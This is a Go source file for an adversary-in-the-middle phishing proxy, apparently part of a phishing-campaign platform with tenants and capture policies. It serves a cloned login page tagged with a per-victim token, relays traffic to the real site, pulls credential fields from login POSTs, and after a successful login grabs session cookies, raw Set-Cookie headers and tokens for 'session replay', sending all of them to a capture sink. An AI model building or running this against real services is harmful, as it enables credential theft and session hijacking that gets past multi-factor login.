package aitmproxy

import (
	"bytes"
	"context"
	"encoding/json"
	"io"
	"log/slog"
	"mime"
	"net/http"
	"net/http/httputil"
	"net/url"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"
)

// HealthPath is served locally by the proxy and never forwarded upstream.
const HealthPath = "/aitmproxy-health"

// Event kinds passed to a CaptureSink.
const (
	KindCreds   = "creds"
	KindSession = "session"
)

// CaptureSink records one proxy capture event through the orchestrator's
// ingest boundary (source="proxy"). kind is "creds" or "session"; token
// attributes the event to a campaign recipient. payload carries field/cookie
// name->value pairs (and, for session captures, the raw Set-Cookie headers of
// the hijacked cookies plus any schema-v2 token_capture values under
// "tokens"). The proxy is policy-blind: it always ships values,
// and the ORCHESTRATOR decides their fate — sanitizeEnginePayload strips them
// from the names-only event, and when the tenant policy is full_capture the
// ingest additionally stores the full payload AES-256-GCM-encrypted in the
// capture vault (M12, ADR-0003). Values exist only in process memory and on
// the callback wire; they are never logged and never persisted unencrypted.
// provenance carries proxy-authored, non-victim metadata merged into the event
// AFTER sanitization (e.g. clone_snapshot_hash); it never contains captured
// values. A nil sink disables capture (the proxy still forwards traffic).
type CaptureSink interface {
	Capture(ctx context.Context, kind, token string, payload, provenance map[string]any, ts time.Time)
}

// tokenKey is the request-context key carrying the victim token through the
// proxy so ModifyResponse can attribute a session hijack to the same recipient.
type tokenKey struct{}

// ProfileStamp identifies the app-profile snapshot an Instance was compiled
// from: the bound profile's row ID, its monotonic version per (tenant, name),
// and the canonical sha256 checksum of the stored spec. All three come from the
// app_profiles row read at proxy start (M14c): the manager records the stamp in
// its RunState so status can detect drift between the live snapshot and the
// profile row, and a reload can swap whole instances (a reload never mutates
// an Instance in place — credCanonical and the reverse proxy are built at
// construction). An instance built without a stamp (tests, engine paths)
// reports the zero stamp, which the API layer omits from responses.
type ProfileStamp struct {
	ID       string
	Version  int
	Checksum string
}

// Instance is a compiled, ready-to-serve proxy for one campaign. It is built
// once at proxy start and serves every request without further profile lookups.
type Instance struct {
	compiled     Compiled
	profileStamp ProfileStamp
	sink         CaptureSink
	logger       *slog.Logger
	rp           *httputil.ReverseProxy
	// credCanonical maps a lowercased observed field name to the configured
	// upstream_field name, so a creds event reports the profile's declared name.
	credCanonical map[string]string
	// clone is the generated login-page clone served at the proxy root (Phase 2),
	// populated by GenerateClone at start. Until then the proxy fails closed.
	clone cloneState
	// tracking, when non-nil, serves the public tracking routes (/t/ and /px/)
	// on this proxy host too, so victim-facing links can point at the same
	// origin victims actually visit (M14b). Mounted before the "/" catch-all.
	tracking http.Handler
}

// NewInstance compiles a profile spec into a servable proxy instance. The spec
// must already be schema-valid and runtime-supported (InstantiateFlow cleared).
// tracking, when non-nil, is mounted at /t/ and /px/ (public click/open
// tracking) on the proxy host, ahead of the upstream catch-all (M14b). stamp
// records which app-profile snapshot the spec came from (M14c); the zero value
// is fine for instances with no DB-backed profile.
func NewInstance(spec map[string]any, sink CaptureSink, logger *slog.Logger, tracking http.Handler, stamp ProfileStamp) (*Instance, error) {
	compiled, err := Compile(spec)
	if err != nil {
		return nil, err
	}
	return NewInstanceFromCompiled(compiled, sink, logger, tracking, stamp), nil
}

// NewInstanceFromCompiled builds an instance from an already-compiled profile
// (used by tests that assert the compilation separately). tracking, when
// non-nil, is mounted at /t/ and /px/ on the proxy host (M14b).
func NewInstanceFromCompiled(compiled Compiled, sink CaptureSink, logger *slog.Logger, tracking http.Handler, stamp ProfileStamp) *Instance {
	if logger == nil {
		logger = slog.Default()
	}
	in := &Instance{
		compiled:      compiled,
		profileStamp:  stamp,
		sink:          sink,
		logger:        logger,
		credCanonical: make(map[string]string, len(compiled.Capture.CredentialFormFields)),
		tracking:      tracking,
	}
	for _, f := range compiled.Capture.CredentialFormFields {
		in.credCanonical[strings.ToLower(f)] = f
	}
	in.rp = in.newReverseProxy()
	return in
}

// Compiled returns the instance's compiled profile (for status reporting/tests).
func (in *Instance) Compiled() Compiled { return in.compiled }

// ProfileStamp exposes the app-profile snapshot this instance was compiled
// from (M14c): read by the manager's RunState so status can compare it
// against the profile row and a reload can audit old -> new.
func (in *Instance) ProfileStamp() ProfileStamp { return in.profileStamp }

// newReverseProxy builds the reverse proxy to the real login origin. Host is
// rewritten so vhost-based origins resolve; TLS verification stays on (the
// upstream is the legitimate origin). Session-hijack detection runs in
// ModifyResponse.
func (in *Instance) newReverseProxy() *httputil.ReverseProxy {
	target := &url.URL{
		Scheme: in.compiled.Upstream.Scheme,
		Host:   in.compiled.Upstream.Host + ":" + strconv.Itoa(in.compiled.Upstream.Port),
	}
	return &httputil.ReverseProxy{
		Director: func(req *http.Request) {
			req.URL.Scheme = target.Scheme
			req.URL.Host = target.Host
			req.Host = in.compiled.Upstream.Host
		},
		Transport: &http.Transport{
			Proxy:                 http.ProxyFromEnvironment,
			MaxIdleConns:          100,
			MaxIdleConnsPerHost:   20,
			IdleConnTimeout:       90 * time.Second,
			TLSHandshakeTimeout:   10 * time.Second,
			ExpectContinueTimeout: 1 * time.Second,
			ForceAttemptHTTP2:     true,
		},
		ModifyResponse: in.modifyResponse,
		ErrorHandler: func(w http.ResponseWriter, r *http.Request, err error) {
			in.logger.Error("aitmproxy upstream error", "method", r.Method, "path", r.URL.Path, "err", err)
			w.WriteHeader(http.StatusBadGateway)
		},
	}
}

// Handler returns the full request handler: a mux (health + injected tracking
// when present + landing + proxy) wrapped in the capture middleware. The
// tracking prefixes are registered BEFORE the "/" catch-all so ServeMux's
// longest-pattern rule routes them to the injected handler, never upstream.
func (in *Instance) Handler() http.Handler {
	mux := http.NewServeMux()
	mux.HandleFunc(HealthPath, func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"status":"ok"}`))
	})
	if in.tracking != nil {
		mux.Handle("/t/", in.tracking)
		mux.Handle("/px/", in.tracking)
	}
	mux.HandleFunc("/", in.rootHandler)
	return in.captureMiddleware(mux)
}

// rootHandler routes the clone root, the generated-asset namespace, and the
// upstream passthrough. Clone assets are served only from the campaign's clone
// directory; the root serves the rendered clone; every other path passes
// through to the real origin (login POST capture, live assets, etc.). When no
// clone is available the proxy fails closed (503) — it never falls back to a
// placeholder.
func (in *Instance) rootHandler(w http.ResponseWriter, r *http.Request) {
	switch {
	case strings.HasPrefix(r.URL.Path, assetPrefix):
		in.serveCloneAsset(w, r)
	case r.URL.Path == "/" && r.Method == http.MethodGet:
		in.serveClone(w, r)
	default:
		in.rp.ServeHTTP(w, r)
	}
}

// serveClone writes the rendered clone with the victim's token injected into the
// form action / internal links (replacing the generation-time sentinel), so the
// capture + tracking chain survives. Fails closed (503) if no clone is ready.
func (in *Instance) serveClone(w http.ResponseWriter, r *http.Request) {
	if !in.clone.ready || len(in.clone.index) == 0 {
		in.failClosed(w)
		return
	}
	token, _ := r.Context().Value(tokenKey{}).(string)
	out := bytes.ReplaceAll(in.clone.index, []byte(tokenSentinel), []byte(url.QueryEscape(token)))
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.Header().Set("Cache-Control", "no-store")
	w.WriteHeader(http.StatusOK)
	_, _ = w.Write(out)
}

// serveCloneAsset serves a generated asset strictly from the campaign's clone
// directory. Traversal outside it, or a missing/unconfigured clone, is a 404 /
// 503 — never arbitrary file access.
func (in *Instance) serveCloneAsset(w http.ResponseWriter, r *http.Request) {
	if !in.clone.ready || in.clone.dir == "" {
		in.failClosed(w)
		return
	}
	full, ok := resolveCloneAsset(in.clone.dir, strings.TrimPrefix(r.URL.Path, assetPrefix))
	if !ok {
		in.notFound(w)
		return
	}
	info, err := os.Stat(full)
	if err != nil || info.IsDir() {
		in.notFound(w)
		return
	}
	data, err := os.ReadFile(full)
	if err != nil {
		in.notFound(w)
		return
	}
	ct := mime.TypeByExtension(filepath.Ext(full))
	if ct == "" {
		ct = "application/octet-stream"
	}
	w.Header().Set("Content-Type", ct)
	w.Header().Set("Cache-Control", "no-store")
	w.WriteHeader(http.StatusOK)
	_, _ = w.Write(data)
}

func (in *Instance) failClosed(w http.ResponseWriter) {
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.WriteHeader(http.StatusServiceUnavailable)
	_, _ = io.WriteString(w, "<!doctype html><title>Unavailable</title><p>Service unavailable.</p>")
}

func (in *Instance) notFound(w http.ResponseWriter) {
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.WriteHeader(http.StatusNotFound)
	_, _ = io.WriteString(w, "<!doctype html><title>Not found</title><p>Not found.</p>")
}

// captureMiddleware strips the victim token (honoring token_query_key), stashes
// it in the request context for response-side attribution, and inspects a
// matching login POST for credential fields.
func (in *Instance) captureMiddleware(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		token := in.takeToken(r)
		r = r.WithContext(context.WithValue(r.Context(), tokenKey{}, token))
		if token != "" && r.Method == http.MethodPost && len(in.credCanonical) > 0 && in.actionMatches(r.URL.Path) {
			in.captureCreds(r, token)
		}
		next.ServeHTTP(w, r)
	})
}

// takeToken extracts and strips the configured token query parameter so it is
// never forwarded upstream.
func (in *Instance) takeToken(r *http.Request) string {
	key := in.compiled.Capture.TokenQueryKey
	if key == "" {
		return ""
	}
	q := r.URL.Query()
	tok := q.Get(key)
	if tok != "" {
		q.Del(key)
		r.URL.RawQuery = q.Encode()
	}
	return tok
}

// actionMatches reports whether a POST path is the login surface to inspect.
// When form_action_contains is set it narrows by substring; otherwise the path
// must be exactly the login path.
func (in *Instance) actionMatches(path string) bool {
	if fa := in.compiled.Capture.FormActionContains; fa != "" {
		return strings.Contains(path, fa)
	}
	return path == in.compiled.LoginPath
}

// captureCreds reads the bounded request body, keeps only allowlisted field
// names, emits a creds event, and restores the body so the proxy forwards it
// unchanged. Values pass upstream untouched; they are stripped at ingest.
func (in *Instance) captureCreds(r *http.Request, token string) {
	if in.sink == nil || r.Body == nil {
		return
	}
	body, err := io.ReadAll(io.LimitReader(r.Body, in.compiled.Capture.MaxBodyBytes))
	if err != nil {
		return
	}
	// Restore the (full, bounded) body for the forward. A body larger than the
	// cap is truncated for inspection only; we still forward what we read plus
	// any remainder without buffering it all.
	r.Body = struct {
		io.Reader
		io.Closer
	}{io.MultiReader(bytes.NewReader(body), r.Body), r.Body}

	fields := parseBodyFields(body, r.Header.Get("Content-Type"))
	hits := map[string]string{}
	for name, val := range fields {
		if canonical, ok := in.credCanonical[name]; ok {
			hits[canonical] = val
		}
	}
	if len(hits) == 0 {
		return
	}
	in.sink.Capture(r.Context(), KindCreds, token, map[string]any{"fields": hits}, in.provenance(), time.Now().UTC())
}

// provenance returns proxy-authored, non-victim metadata stamped onto every
// capture event (the clone snapshot hash, alongside the campaign's frozen
// profile_checksum added downstream). nil when no clone has been generated.
func (in *Instance) provenance() map[string]any {
	if in.clone.hash == "" {
		return nil
	}
	return map[string]any{"clone_snapshot_hash": in.clone.hash}
}

// modifyResponse is the response-side pipeline (schema v2): it reads the body
// once when any stage needs it, evaluates the session success indicators
// against the ORIGINAL body, emits the session_hijacked event (token_capture
// values merged), and only then applies live sub_filters rewriting. Detection
// and token extraction deliberately see the original body: rewriting happens
// after them so captured values are never mangled by the proxy's own
// replacements. The proxy stays policy-blind: values are stripped at ingest
// for capture_only tenants, and vaulted encrypted there for full_capture
// tenants (M12, ADR-0003). Live rewriting runs regardless of capture — it
// shapes what the victim sees, not what is recorded.
func (in *Instance) modifyResponse(resp *http.Response) error {
	sfs := in.subFiltersFor(resp.Header.Get("Content-Type"))
	var body []byte
	rewritable := false // body was fully buffered, so it may be swapped
	if in.compiled.NeedsBody {
		body = in.readBoundedBody(resp)
		// len == cap means only a (possibly truncated) prefix was read; a
		// prefix is never rewritten — that would corrupt the remainder.
		rewritable = int64(len(body)) < in.compiled.Capture.MaxBodyBytes &&
			int64(len(body)) <= MaxSubfilterBodyBytes
	} else if len(sfs) > 0 {
		body = in.readBodyForRewrite(resp)
		rewritable = int64(len(body)) <= MaxSubfilterBodyBytes
	}
	token, _ := resp.Request.Context().Value(tokenKey{}).(string)
	if in.sink != nil && token != "" && in.successMatches(resp, body) {
		in.emitSession(resp, token, body)
	}
	if rewritable && len(sfs) > 0 {
		in.applySubFilters(resp, body, sfs)
	}
	return nil
}

// emitSession records a session_hijacked event carrying the hijacked cookie
// name->value pairs plus the raw Set-Cookie headers of those cookies, the
// non-secret upstream host, and any token_capture extractions under "tokens".
func (in *Instance) emitSession(resp *http.Response, token string, body []byte) {
	cookieNames := in.hijackedCookieNames(resp)
	cookieVals := responseCookieValues(resp)
	cookies := make(map[string]string, len(cookieNames))
	for _, name := range cookieNames {
		cookies[name] = cookieVals[name] // "" when the cookie was not set on this response
	}
	payload := map[string]any{"cookies": cookies}
	if host := in.compiled.Upstream.Host; host != "" {
		payload["host"] = host
	}
	if raws := rawSetCookies(resp, cookieNames); len(raws) > 0 {
		payload["set_cookie"] = raws
	}
	if tokens := extractTokens(resp, body, in.compiled.TokenCapture); len(tokens) > 0 {
		payload["tokens"] = tokens
	}
	in.sink.Capture(resp.Request.Context(), KindSession, token, payload, in.provenance(), time.Now().UTC())
}

// successMatches evaluates the compiled indicators in order against the
// response and the body modifyResponse already read (empty when none was
// needed — body reading is owned there so indicators and token extraction
// both see the original body).
func (in *Instance) successMatches(resp *http.Response, body []byte) bool {
	setCookies := responseCookieNames(resp)
	for _, ind := range in.compiled.SuccessIndicators {
		switch ind.Type {
		case IndicatorCookieSet:
			if setCookies[ind.Name] {
				return true
			}
		case IndicatorStatusCode:
			if resp.StatusCode == ind.Code {
				return true
			}
		case IndicatorURLRedirect:
			if loc := resp.Header.Get("Location"); loc != "" && (ind.Location == "" || strings.Contains(loc, ind.Location)) {
				return true
			}
		case IndicatorBodyRegex:
			if ind.Pattern != nil && ind.Pattern.Match(body) {
				return true
			}
		}
	}
	return false
}

// readBoundedBody reads up to MaxBodyBytes for inspection and restores the full
// body (inspected prefix + un-buffered remainder) for the client.
func (in *Instance) readBoundedBody(resp *http.Response) []byte {
	if resp.Body == nil {
		return nil
	}
	buf, _ := io.ReadAll(io.LimitReader(resp.Body, in.compiled.Capture.MaxBodyBytes))
	resp.Body = struct {
		io.Reader
		io.Closer
	}{io.MultiReader(bytes.NewReader(buf), resp.Body), resp.Body}
	return buf
}

// readBodyForRewrite reads the response body for live rewriting when no
// body_regex indicator already forced a read. Compressed bodies (any
// Content-Encoding other than identity) are skipped — rewriting must not
// corrupt encoded streams, and matching tokens against compressed bytes would
// be meaningless. The read is capped at MaxSubfilterBodyBytes+1 so oversize
// bodies are detected; whatever was read is always restored to the stream
// (prefix + remainder), so the victim still receives the complete body.
func (in *Instance) readBodyForRewrite(resp *http.Response) []byte {
	if resp.Body == nil {
		return nil
	}
	if enc := strings.TrimSpace(resp.Header.Get("Content-Encoding")); enc != "" && !strings.EqualFold(enc, "identity") {
		return nil
	}
	buf, _ := io.ReadAll(io.LimitReader(resp.Body, MaxSubfilterBodyBytes+1))
	resp.Body = struct {
		io.Reader
		io.Closer
	}{io.MultiReader(bytes.NewReader(buf), resp.Body), resp.Body}
	return buf
}

// subFiltersFor returns the compiled sub_filters whose content-type set
// contains this response's media type (parameter-stripped, lowercased). An
// unparseable, absent, or unmatched Content-Type disables rewriting.
func (in *Instance) subFiltersFor(contentType string) []SubFilter {
	if len(in.compiled.SubFilters) == 0 {
		return nil
	}
	mt, _, err := mime.ParseMediaType(contentType)
	if err != nil {
		mt = contentType
	}
	mt = strings.ToLower(strings.TrimSpace(mt))
	if mt == "" {
		return nil
	}
	var out []SubFilter
	for _, sf := range in.compiled.SubFilters {
		if containsStr(sf.ContentTypes, mt) {
			out = append(out, sf)
		}
	}
	return out
}

// extractTokens evaluates the compiled token_capture rules against the success
// response. in=header matches the named response header's first value; in=body
// matches the bounded body modifyResponse read (compressed bodies are never
// decoded, so they yield nothing). Group 0 yields the whole match, n>0 the nth
// submatch; a non-matching rule contributes nothing.
func extractTokens(resp *http.Response, body []byte, rules []TokenCaptureRule) map[string]string {
	if len(rules) == 0 {
		return nil
	}
	out := make(map[string]string, len(rules))
	for _, rule := range rules {
		switch rule.In {
		case TokenInHeader:
			hv := resp.Header.Get(rule.Header)
			if hv == "" {
				continue
			}
			if m := rule.Re.FindStringSubmatch(hv); m != nil && rule.Group < len(m) {
				out[rule.Name] = m[rule.Group]
			}
		case TokenInBody:
			if len(body) == 0 {
				continue
			}
			if m := rule.Re.FindSubmatch(body); m != nil && rule.Group < len(m) {
				out[rule.Name] = string(m[rule.Group])
			}
		}
	}
	return out
}

// applySubFilters runs the matching sub_filters sequentially over the fully
// buffered body and, when anything changed, swaps the response body and fixes
// Content-Length (both the framed length and the header when present).
func (in *Instance) applySubFilters(resp *http.Response, body []byte, sfs []SubFilter) {
	if len(body) == 0 || len(sfs) == 0 {
		return
	}
	out := body
	for _, sf := range sfs {
		out = sf.Match.ReplaceAll(out, sf.Replace)
	}
	if bytes.Equal(out, body) {
		return
	}
	resp.ContentLength = int64(len(out))
	if resp.Header.Get("Content-Length") != "" {
		resp.Header.Set("Content-Length", strconv.Itoa(len(out)))
	}
	resp.Body = io.NopCloser(bytes.NewReader(out))
}

// hijackedCookieNames returns the configured session cookie names that the
// upstream actually set on this (successful) response.
func (in *Instance) hijackedCookieNames(resp *http.Response) []string {
	set := responseCookieNames(resp)
	out := make([]string, 0, len(in.compiled.SessionCookieNames))
	for _, name := range in.compiled.SessionCookieNames {
		if set[name] {
			out = append(out, name)
		}
	}
	// Fall back to the declared shape if success fired via a non-cookie
	// indicator (redirect/status) — the hijack still concerns these cookies.
	if len(out) == 0 {
		out = append(out, in.compiled.SessionCookieNames...)
	}
	return out
}

// --- helpers --------------------------------------------------------------

// responseCookieNames collects the Set-Cookie names on a response.
func responseCookieNames(resp *http.Response) map[string]bool {
	out := map[string]bool{}
	for _, sc := range resp.Header.Values("Set-Cookie") {
		if name, _, ok := splitCookie(sc); ok {
			out[name] = true
		}
	}
	return out
}

func splitCookie(sc string) (name, value string, ok bool) {
	parts := strings.SplitN(sc, "=", 2)
	if len(parts) != 2 {
		return "", "", false
	}
	name = strings.TrimSpace(parts[0])
	rest := parts[1]
	if idx := strings.IndexByte(rest, ';'); idx >= 0 {
		rest = rest[:idx]
	}
	return name, strings.TrimSpace(rest), name != ""
}

// responseCookieValues collects the Set-Cookie name->value pairs on a
// response (first occurrence wins, mirroring how the hijacked session cookies
// this proxy tracks resolve in a browser).
func responseCookieValues(resp *http.Response) map[string]string {
	out := map[string]string{}
	for _, sc := range resp.Header.Values("Set-Cookie") {
		if name, value, ok := splitCookie(sc); ok {
			if _, seen := out[name]; !seen {
				out[name] = value
			}
		}
	}
	return out
}

// rawSetCookies returns the raw Set-Cookie header values whose cookie name is
// one of want (the hijacked session cookies), preserving header order so the
// vault keeps the full cookie attributes (Path, Domain, Secure, HttpOnly,
// SameSite, Expires) needed for faithful session replay.
func rawSetCookies(resp *http.Response, want []string) []string {
	set := make(map[string]bool, len(want))
	for _, n := range want {
		set[n] = true
	}
	out := make([]string, 0)
	for _, sc := range resp.Header.Values("Set-Cookie") {
		if name, _, ok := splitCookie(sc); ok && set[name] {
			out = append(out, sc)
		}
	}
	return out
}

// parseBodyFields extracts a flat lowercased name->value map from urlencoded or
// JSON bodies (the two login POST encodings Phase 1 handles).
func parseBodyFields(body []byte, contentType string) map[string]string {
	out := map[string]string{}
	ct := strings.ToLower(strings.TrimSpace(contentType))
	switch {
	case strings.HasPrefix(ct, "application/x-www-form-urlencoded"):
		if vals, err := url.ParseQuery(string(body)); err == nil {
			for k, v := range vals {
				if len(v) > 0 {
					out[strings.ToLower(k)] = v[0]
				}
			}
		}
	case strings.HasPrefix(ct, "application/json"):
		var m map[string]any
		if err := json.Unmarshal(body, &m); err == nil {
			for k, v := range m {
				switch t := v.(type) {
				case string:
					out[strings.ToLower(k)] = t
				case float64:
					out[strings.ToLower(k)] = strconv.FormatFloat(t, 'f', -1, 64)
				}
			}
		}
	}
	return out
}
